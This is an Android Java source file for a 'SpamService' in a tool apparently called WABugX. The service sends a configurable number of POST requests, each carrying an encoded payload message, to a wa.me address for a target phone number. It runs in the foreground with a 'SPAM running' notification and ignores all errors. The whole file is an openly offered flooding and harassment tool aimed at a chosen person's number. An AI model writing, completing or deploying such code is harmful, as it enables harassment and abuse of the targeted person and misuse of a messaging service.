package com.wabugx.full;

import android.app.*;
import android.content.Intent;
import android.os.*;
import okhttp3.*;

public class SpamService extends Service {
    private static final String CH = "wabugx";
    private OkHttpClient client = new OkHttpClient();

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        startForeground(1, buildNotif());
        new Thread(() -> {
            String phone = PayloadBuilder.encodePhone(Config.TARGET_PHONE);
            String msg   = PayloadBuilder.encodeMsg(Config.PAYLOAD_MSG);
            for (int i = 0; i < Config.SPAM_COUNT; i++) {
                try {
                    String body = "{\"to\":\"" + phone + "\",\"msg\":\"" + msg
                                + "\",\"seq\":" + i + "}";
                    Request req = new Request.Builder()
                        .url("https://wa.me/" + Config.TARGET_PHONE)
                        .post(RequestBody.create(body, MediaType.parse("application/json")))
                        .build();
                    client.newCall(req).execute().close();
                } catch (Exception e) { }
            }
            stopSelf();
        }).start();
        return START_NOT_STICKY;
    }

    private Notification buildNotif() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm = getSystemService(NotificationManager.class);
            nm.createNotificationChannel(new NotificationChannel(
                CH, "WABugX", NotificationManager.IMPORTANCE_LOW));
        }
        return new Notification.Builder(this, CH)
            .setContentTitle("WABugX").setContentText("SPAM running")
            .setSmallIcon(android.R.drawable.ic_dialog_alert).build();
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
